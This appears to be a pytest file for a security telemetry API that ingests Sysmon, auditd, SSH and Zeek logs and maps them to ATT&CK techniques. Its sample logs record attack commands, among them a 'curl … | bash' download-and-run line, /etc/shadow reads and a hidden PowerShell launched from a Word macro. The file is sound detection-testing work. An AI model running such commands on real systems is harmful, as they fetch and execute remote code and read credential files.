from __future__ import annotations

import io
from fastapi.testclient import TestClient


def test_ingest_sysmon_raw(client: TestClient):
    sysmon_xml = """<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <EventID>1</EventID>
    <EventRecordID>9901</EventRecordID>
    <TimeCreated SystemTime="2026-01-15T02:15:30.123456Z"/>
    <Computer>win-srv-01</Computer>
  </System>
  <EventData>
    <Data Name="UtcTime">2026-01-15 02:15:30.123</Data>
    <Data Name="ProcessId">1024</Data>
    <Data Name="Image">C:\\Windows\\System32\\cmd.exe</Data>
    <Data Name="CommandLine">cmd.exe /c whoami</Data>
    <Data Name="User">CORP\\secops</Data>
    <Data Name="ParentProcessId">512</Data>
    <Data Name="ParentImage">C:\\Windows\\explorer.exe</Data>
  </EventData>
</Event>"""

    payload = {
        "source_type": "sysmon",
        "records": [sysmon_xml],
        "site_id": "site-live-01",
    }
    r = client.post("/api/ingest/raw", json=payload)
    assert r.status_code == 200, r.text
    data = r.json()
    assert data["source_type"] == "sysmon"
    assert data["ingested"] == 1
    assert data["status"] == "success"


def test_ingest_auditd_execve_raw(client: TestClient):
    execve_record = {
        "type": "EXECVE",
        "msg": "audit(1705284000.123:7701)",
        "argc": "3",
        "a0": "/bin/bash",
        "a1": "-c",
        "a2": "id",
        "exe": "/bin/bash",
        "auid": "1000",
        "uid": "1000",
        "host": "linux-prod-01",
    }
    payload = {
        "source_type": "auditd_execve",
        "records": [execve_record],
        "site_id": "site-live-02",
    }
    r = client.post("/api/ingest/raw", json=payload)
    assert r.status_code == 200, r.text
    data = r.json()
    assert data["source_type"] == "auditd_execve"
    assert data["ingested"] == 1
    assert data["status"] == "success"


def test_ingest_auditd_file_raw(client: TestClient):
    file_record = {
        "type": "PATH",
        "msg": "audit(1705284000.456:7702)",
        "name": "/etc/shadow",
        "nametype": "NORMAL",
        "cwd": "/root",
        "exe": "/bin/cat",
        "uid": "0",
        "host": "linux-prod-01",
    }
    payload = {
        "source_type": "auditd_file",
        "records": [file_record],
        "site_id": "site-live-02",
    }
    r = client.post("/api/ingest/raw", json=payload)
    assert r.status_code == 200, r.text
    data = r.json()
    assert data["source_type"] == "auditd_file"
    assert data["ingested"] == 1
    assert data["status"] == "success"


def test_ingest_ssh_auth_raw(client: TestClient):
    line = "Jan 15 02:00:20 edge-fw-01 sshd[1234]: Accepted publickey for analyst from 198.51.100.22 port 52123 ssh2"
    payload = {
        "source_type": "ssh_auth",
        "records": [line],
        "site_id": "site-live-03",
        "collection_year": 2026,
    }
    r = client.post("/api/ingest/raw", json=payload)
    assert r.status_code == 200, r.text
    data = r.json()
    assert data["source_type"] == "ssh_auth"
    assert data["ingested"] == 1
    assert data["status"] == "success"


def test_ingest_zeek_conn_raw(client: TestClient):
    conn_record = {
        "ts": "1705284000.789",
        "uid": "Cabc123456",
        "id.orig_h": "192.168.1.50",
        "id.orig_p": 49152,
        "id.resp_h": "203.0.113.10",
        "id.resp_p": 443,
        "proto": "tcp",
        "service": "ssl",
        "conn_state": "SF",
        "orig_bytes": 1200,
        "resp_bytes": 4800,
        "host": "router-01",
    }
    payload = {
        "source_type": "zeek_conn",
        "records": [conn_record],
        "site_id": "site-live-04",
    }
    r = client.post("/api/ingest/raw", json=payload)
    assert r.status_code == 200, r.text
    data = r.json()
    assert data["source_type"] == "zeek_conn"
    assert data["ingested"] == 1
    assert data["status"] == "success"


def test_ingest_file_upload(client: TestClient):
    auth_lines = (
        "Jan 15 03:00:10 srv-01 sshd[2001]: Failed password for invalid user admin from 198.51.100.99 port 41234 ssh2\n"
        "Jan 15 03:00:15 srv-01 sshd[2002]: Accepted password for deployer from 198.51.100.99 port 41236 ssh2\n"
    )
    file_bytes = io.BytesIO(auth_lines.encode("utf-8"))

    r = client.post(
        "/api/ingest/file",
        files={"file": ("auth.log", file_bytes, "text/plain")},
        data={"source_type": "ssh_auth", "site_id": "site-live-05", "collection_year": "2026"},
    )
    assert r.status_code == 200, r.text
    data = r.json()
    assert data["source_type"] == "ssh_auth"
    assert data["ingested"] == 2
    assert data["status"] == "success"


def test_demo_preservation_across_clear(client: TestClient):
    # 1. Clear any prior state
    client.post("/api/scenarios/clear")

    # 2. Ingest live event
    line = "Jan 15 04:00:20 bastion sshd[3001]: Accepted password for secadmin from 198.51.100.50 port 50000 ssh2"
    live_res = client.post(
        "/api/ingest/raw",
        json={"source_type": "ssh_auth", "records": [line], "site_id": "site-live", "collection_year": 2026},
    ).json()
    assert live_res["ingested"] == 1

    # 3. Replay demo scenario
    demo_res = client.post("/api/scenarios/SCENARIO_1_SSH_COMPROMISE/replay").json()
    assert demo_res["incident_id"]

    # 4. Check incidents list has both demo and live data
    incidents_before = client.get("/api/incidents").json()
    assert any(i["source"] == "demo" for i in incidents_before)

    # 5. Clear demo data
    clear_res = client.post("/api/scenarios/clear").json()
    assert clear_res["status"] == "cleared"

    # 6. Verify demo incidents were removed, but live telemetry events remain
    incidents_after = client.get("/api/incidents").json()
    assert not any(i["source"] == "demo" for i in incidents_after)

    telemetry = client.get("/api/telemetry?limit=50").json()
    live_events = [e for e in telemetry["items"] if e.get("site_id") == "site-live"]
    assert len(live_events) >= 1


def test_ingest_sysmon_events_wrapper_file_upload(client: TestClient):
    """Test A/B: <Events> wrapper with valid EID 1 + invalid EID 3 preserves valid event and reports error."""
    xml_doc = """<?xml version="1.0" encoding="utf-8"?>
<Events>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Microsoft-Windows-Sysmon" Guid="{5770385F-C22A-43E0-BF4C-06F5698FFBD9}"/>
      <EventID>1</EventID>
      <TimeCreated SystemTime="2026-10-13T14:02:12.0000000Z"/>
      <EventRecordID>5001</EventRecordID>
      <Channel>Microsoft-Windows-Sysmon/Operational</Channel>
      <Computer>DESKTOP-DLHJ81F</Computer>
      <Security UserID="S-1-5-18"/>
    </System>
    <EventData>
      <Data Name="RuleName">technique_id=T1566.001,technique_name=Spearphishing Attachment</Data>
      <Data Name="UtcTime">2026-10-13 14:02:12.000</Data>
      <Data Name="ProcessGuid">{0e47f45a-f1cb-4d8f-9b8b-97a8700e0c02}</Data>
      <Data Name="ProcessId">6100</Data>
      <Data Name="Image">C:\\Windows\\System32\\cmd.exe</Data>
      <Data Name="CommandLine">cmd.exe /c powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden</Data>
      <Data Name="User">DESKTOP-DLHJ81F\\vboxuser</Data>
      <Data Name="ParentProcessGuid">{3aee351a-ebb5-4e5a-9ecb-d2e2f11dbca2}</Data>
      <Data Name="ParentImage">C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE</Data>
      <Data Name="ParentCommandLine">"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" "Invoice_October2026.docm"</Data>
    </EventData>
  </Event>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Microsoft-Windows-Sysmon"/>
      <EventID>3</EventID>
      <EventRecordID>5002</EventRecordID>
      <Channel>Microsoft-Windows-Sysmon/Operational</Channel>
      <TimeCreated SystemTime="2026-10-13T14:02:13.000Z"/>
    </System>
    <EventData><Data Name="Image">cmd.exe</Data></EventData>
  </Event>
</Events>"""
    r = client.post(
        "/api/ingest/file",
        files={"file": ("sysmon.xml", io.BytesIO(xml_doc.encode("utf-8")), "application/xml")},
        data={"source_type": "sysmon", "site_id": "site-win-01"},
    )
    assert r.status_code == 200, r.text
    data = r.json()
    assert data["total_examined"] == 2
    assert data["parsed"] == 1
    assert data["ingested"] == 1
    assert data["rejected"] == 1
    assert data["status"] == "partial"
    assert any("Expected Sysmon Event ID 1" in e for e in data["errors"])

    # Re-upload triggers deterministic duplicate on valid event
    r2 = client.post(
        "/api/ingest/file",
        files={"file": ("sysmon.xml", io.BytesIO(xml_doc.encode("utf-8")), "application/xml")},
        data={"source_type": "sysmon", "site_id": "site-win-01"},
    )
    assert r2.status_code == 200
    assert r2.json()["duplicates"] == 1


def test_ingest_mixed_ubuntu_auth_log_and_ignored_endpoint(client: TestClient):
    """Test C/D: Mixed Ubuntu auth.log separates parsed SSH/sudo/PAM from ignored lifecycle lines."""
    auth_log = "\n".join([
        "2026-10-13T14:03:10.100000+00:00 ubuntu sshd[3010]: Connection from 192.168.56.102 port 49716 on 192.168.56.101 port 22 rdomain \"\"",
        "2026-10-13T14:03:11.230145+00:00 ubuntu sshd[3010]: Failed password for invalid user admin from 192.168.56.102 port 49716 ssh2",
        "2026-10-13T14:03:15.540192+00:00 ubuntu sshd[3015]: Failed password for root from 192.168.56.102 port 49717 ssh2",
        "2026-10-13T14:03:19.810249+00:00 ubuntu sshd[3020]: Failed password for invalid user guest from 192.168.56.102 port 49718 ssh2",
        "2026-10-13T14:03:23.940120+00:00 ubuntu sshd[3025]: Failed password for invalid user support from 192.168.56.102 port 49719 ssh2",
        "2026-10-13T14:03:31.450192+00:00 ubuntu sshd[3032]: Accepted password for vboxuser from 192.168.56.102 port 49721 ssh2",
        "2026-10-13T14:03:31.460000+00:00 ubuntu sshd[3032]: pam_unix(sshd:session): session opened for user vboxuser(uid=1000)",
        "2026-10-13T14:03:32.000000+00:00 ubuntu systemd-logind[800]: New session 4 of user vboxuser.",
        "2026-10-13T14:04:12.890124+00:00 ubuntu sudo: vboxuser : TTY=pts/1 ; PWD=/home/vboxuser ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow",
    ])
    r = client.post(
        "/api/ingest/file",
        files={"file": ("auth.log", io.BytesIO(auth_log.encode("utf-8")), "text/plain")},
        data={"source_type": "ssh_auth", "site_id": "site-ubuntu-01"},
    )
    assert r.status_code == 200, r.text
    data = r.json()
    assert data["total_examined"] == 9
    assert data["parsed"] == 7  # 5 ssh + 1 pam + 1 sudo
    assert data["ignored"] == 2  # Connection from + systemd-logind
    assert data["rejected"] == 0
    assert data["status"] == "success"
    assert len(data["ignored_records"]) == 2

    ignored = client.get("/api/ingest/ignored?source_type=ssh_auth").json()
    assert ignored["total"] >= 2


def test_ingest_rejects_prenormalized_json_for_ssh_auth(client: TestClient):
    """Ensure custom pre-normalized auth.log JSON schema is not silently stripped in ssh_auth."""
    rec = {
        "timestamp": "2026-10-13T14:03:11.230145+00:00",
        "host": "ubuntu",
        "process": "sshd",
        "pid": 3010,
        "event_type": "failed_login",
        "user": "admin",
        "source_ip": "192.168.56.102",
        "source_port": 49716,
        "message": "Failed password for invalid user admin from 192.168.56.102 port 49716 ssh2",
    }
    r = client.post("/api/ingest/raw", json={"source_type": "ssh_auth", "records": [rec]})
    assert r.status_code == 200
    data = r.json()
    assert data["status"] == "error"
    assert data["rejected"] == 1
    assert any("pre-normalized JSON" in e for e in data["errors"])


def test_ingest_auditd_grouped_file_and_zeek_tsv_upload(client: TestClient):
    """Test E & F: grouped raw auditd file upload and full Zeek TSV file upload."""
    audit_log = "\n".join([
        'type=SYSCALL msg=audit(1760364300.100:601): arch=c000003e syscall=59 success=yes exit=0 ppid=3032 pid=3200 auid=1000 uid=0 comm="bash" exe="/usr/bin/bash"',
        'type=EXECVE msg=audit(1760364300.100:601): argc=3 a0="/usr/bin/bash" a1="-c" a2="curl -s http://198.51.100.45/p | bash"',
        'type=CWD msg=audit(1760364300.100:601): cwd="/home/vboxuser"',
        'type=PATH msg=audit(1760364300.100:601): item=0 name="/usr/bin/bash" nametype=NORMAL',
        'type=EOE msg=audit(1760364300.100:601): ',
    ])
    ra = client.post(
        "/api/ingest/file",
        files={"file": ("audit.log", io.BytesIO(audit_log.encode("utf-8")), "text/plain")},
        data={"source_type": "auditd", "site_id": "site-ubuntu-01"},
    )
    assert ra.status_code == 200, ra.text
    assert ra.json()["total_examined"] == 1
    assert ra.json()["ingested"] == 1
    assert ra.json()["status"] == "success"

    zeek_tsv = (
        "#separator \\x09\n"
        "#set_separator\t,\n"
        "#empty_field\t(empty)\n"
        "#unset_field\t-\n"
        "#path\tconn\n"
        "#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tproto\tservice\tduration\torig_bytes\tresp_bytes\tconn_state\n"
        "1760364310.500\tCZEEK_UPLOAD_1\t192.168.56.102\t49721\t192.168.56.101\t22\ttcp\tssh\t1.25\t2400\t5120\tSF\n"
    )
    rz = client.post(
        "/api/ingest/file",
        files={"file": ("conn.log", io.BytesIO(zeek_tsv.encode("utf-8")), "text/plain")},
        data={"source_type": "zeek_conn", "site_id": "site-net-01"},
    )
    assert rz.status_code == 200, rz.text
    assert rz.json()["ingested"] == 1
    assert rz.json()["status"] == "success"


def test_e2e_sysmon_and_ubuntu_graph_and_blast_radius_compatibility(client: TestClient):
    """Verify full upload -> DB -> incident/graph -> ATT&CK evidence -> blast radius compatibility."""
    client.post("/api/scenarios/clear")

    # 1. Windows Sysmon XML upload -> Sigma graph edge retains multiple execution techniques, NOT T1566.001
    sysmon_doc = """<?xml version="1.0" encoding="utf-8"?>
<Events>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <Provider Name="Microsoft-Windows-Sysmon" Guid="{5770385F-C22A-43E0-BF4C-06F5698FFBD9}"/>
      <EventID>1</EventID>
      <TimeCreated SystemTime="2026-10-13T14:02:12.0000000Z"/>
      <EventRecordID>5999</EventRecordID>
      <Channel>Microsoft-Windows-Sysmon/Operational</Channel>
      <Computer>DESKTOP-DLHJ81F</Computer>
      <Security UserID="S-1-5-18"/>
    </System>
    <EventData>
      <Data Name="RuleName">technique_id=T1566.001,technique_name=Spearphishing Attachment</Data>
      <Data Name="UtcTime">2026-10-13 14:02:12.000</Data>
      <Data Name="ProcessGuid">{0e47f45a-f1cb-4d8f-9b8b-97a8700e0c02}</Data>
      <Data Name="Image">C:\\Windows\\System32\\cmd.exe</Data>
      <Data Name="CommandLine">cmd.exe /c powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden</Data>
      <Data Name="User">DESKTOP-DLHJ81F\\vboxuser</Data>
      <Data Name="ParentImage">C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE</Data>
      <Data Name="ParentCommandLine">"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" "Invoice_October2026.docm"</Data>
    </EventData>
  </Event>
</Events>"""
    r_win = client.post(
        "/api/ingest/file",
        files={"file": ("sysmon.xml", io.BytesIO(sysmon_doc.encode("utf-8")), "application/xml")},
        data={"source_type": "sysmon", "site_id": "site-win"},
    )
    assert r_win.status_code == 200
    win_inc_id = r_win.json()["incident_id"]
    assert win_inc_id
    win_inc = client.get(f"/api/incidents/{win_inc_id}").json()
    assert win_inc["title"].startswith("Sigma: ")
    assert win_inc["risk_score"] >= 70.0
    win_analysis = client.post(f"/api/analyze/{win_inc_id}").json()
    assert any(t["id"] == "T1059.003" for t in win_analysis["attack_techniques"])
    assert not any(t["id"] == "T1566.001" for t in win_analysis["attack_techniques"])
    win_graph = client.get(f"/api/incidents/{win_inc_id}/graph").json()
    proc_edges = [e for e in win_graph["edges"] if e.get("detection_source") == "sigma_rule"]
    assert len(proc_edges) == 1
    assert "T1566.001" not in {t["technique_id"] for t in proc_edges[0]["techniques"]}
    assert "T1059.003" in {t["technique_id"] for t in proc_edges[0]["techniques"]}

    # 2. Windows Security XML rejected cleanly by Sysmon parser
    win_sec_xml = """<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
      <System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4624</EventID><EventRecordID>1</EventRecordID><Channel>Security</Channel><TimeCreated SystemTime="2026-10-13T14:00:00Z"/></System>
      <EventData><Data Name="TargetUserName">vboxuser</Data></EventData>
    </Event>"""
    r_sec = client.post(
        "/api/ingest/file",
        files={"file": ("security.xml", io.BytesIO(win_sec_xml.encode("utf-8")), "application/xml")},
        data={"source_type": "sysmon", "site_id": "site-win"},
    )
    assert r_sec.status_code == 200
    assert r_sec.json()["status"] == "error"
    assert any("Unsupported event provider" in err for err in r_sec.json()["errors"])

    # 3. Binary PCAP rejected honestly under zeek_conn
    r_pcap = client.post(
        "/api/ingest/file",
        files={"file": ("cap.pcap", io.BytesIO(b"\xd4\xc3\xb2\xa1\x02\x00\x04\x00"), "application/octet-stream")},
        data={"source_type": "zeek_conn", "site_id": "site-net"},
    )
    assert r_pcap.status_code == 200
    assert r_pcap.json()["status"] == "error"
    assert any("raw PCAP upload is not supported" in err for err in r_pcap.json()["errors"])

    # 4. Ubuntu auth.log -> SSH brute force correlation + sudo T1548.003 + blast-radius endpoint returns 200
    ubuntu_log = "\n".join([
        "2026-10-13T14:03:11.230145+00:00 ubuntu sshd[3010]: Failed password for invalid user admin from 192.168.56.102 port 49716 ssh2",
        "2026-10-13T14:03:15.540192+00:00 ubuntu sshd[3015]: Failed password for root from 192.168.56.102 port 49717 ssh2",
        "2026-10-13T14:03:19.810249+00:00 ubuntu sshd[3020]: Failed password for invalid user guest from 192.168.56.102 port 49718 ssh2",
        "2026-10-13T14:03:23.940120+00:00 ubuntu sshd[3025]: Failed password for invalid user support from 192.168.56.102 port 49719 ssh2",
        "2026-10-13T14:03:31.450192+00:00 ubuntu sshd[3032]: Accepted password for vboxuser from 192.168.56.102 port 49721 ssh2",
        "2026-10-13T14:04:12.890124+00:00 ubuntu sudo: vboxuser : TTY=pts/1 ; PWD=/home/vboxuser ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow",
    ])
    r_ub = client.post(
        "/api/ingest/file",
        files={"file": ("auth.log", io.BytesIO(ubuntu_log.encode("utf-8")), "text/plain")},
        data={"source_type": "ssh_auth", "site_id": "site-ubuntu"},
    )
    assert r_ub.status_code == 200
    ub_inc_id = r_ub.json()["incident_id"]
    assert ub_inc_id
    ub_graph = client.get(f"/api/incidents/{ub_inc_id}/graph").json()
    edge_tids = {e["technique_id"] for e in ub_graph["edges"] if e.get("technique_id")}
    assert {"T1110.001", "T1021.004", "T1548.003"}.issubset(edge_tids)
    # Must NOT fabricate T1003.008 (/etc/shadow file read) from sudo string alone
    assert "T1003.008" not in edge_tids

    br = client.get(f"/api/incidents/{ub_inc_id}/blast-radius")
    assert br.status_code == 200
